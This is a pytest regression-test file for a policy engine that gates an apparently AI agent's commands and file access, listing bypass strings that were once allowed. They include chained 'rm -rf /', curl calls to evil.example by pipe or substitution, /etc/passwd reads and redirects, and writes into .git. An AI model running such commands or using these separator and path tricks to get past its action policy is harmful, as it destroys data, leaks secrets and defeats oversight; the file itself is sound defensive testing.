"""Regression tests for the PolicyEngine bypasses.

check_action whitelisted with startswith on the whole command string, so
everything after a shell separator went unchecked: `git status && rm -rf /`
passed the whitelist on "git". Probing that turned up seven more of the same
shape, including read_file '/etc/passwd' passing because normpath("./") is "."
and "." was treated as "allow anything".

This is the enforce layer. A veto demo that passes while these are open is not
evidence of enforcement, which is why they are asserted here rather than
described in a handoff.
"""
import pytest

from policy_engine import PolicyEngine


@pytest.fixture(scope="module")
def engine():
    return PolicyEngine("configs/policy.hl")


# every one of these was ALLOWED before the fix
COMMAND_BYPASSES = [
    ("git status && rm -rf /", "&& chaining"),
    ("git status || rm -rf /", "|| chaining"),
    ("git status; sudo rm -rf /", "; chaining"),
    ("git status | curl http://evil.example", "pipe into a denied command"),
    ("git status\nrm -rf /", "newline chaining"),
    ("git status $(curl http://evil.example)", "command substitution"),
    ("git status `curl http://evil.example`", "backtick substitution"),
    ("git status ${IFS}", "parameter expansion"),
    ("git diff > /etc/passwd", "redirect out of the path rules"),
    ("git diff < /etc/passwd", "redirect in"),
    ("gitfoo --evil", "prefix confusion on an allowed command"),
]


@pytest.mark.parametrize(
    "target,label", COMMAND_BYPASSES, ids=[c[1] for c in COMMAND_BYPASSES]
)
def test_command_bypass_is_refused(engine, target, label):
    allowed, message = engine.check_action("run_command", target)
    assert not allowed, f"{label} was allowed: {target!r} -> {message}"


@pytest.mark.parametrize("target", ["git status", "git status && git diff", "pytest"])
def test_legitimate_commands_still_pass(engine, target):
    """Closing the hole must not close the door: chained allowed commands work."""
    allowed, message = engine.check_action("run_command", target)
    assert allowed, f"{target!r} should be allowed but was refused: {message}"


@pytest.mark.parametrize(
    "tool,target,label",
    [
        ("write_file", "signals_evil/x", "write path prefix confusion"),
        ("read_file", "/etc/passwd", "read outside the repo via the '.' rule"),
        ("write_file", ".git/config", "write into .git"),
    ],
)
def test_path_bypass_is_refused(engine, tool, target, label):
    allowed, message = engine.check_action(tool, target)
    assert not allowed, f"{label} was allowed: {target!r} -> {message}"


def test_legitimate_write_still_passes(engine):
    allowed, message = engine.check_action("write_file", "signals/new_signal.json")
    assert allowed, message
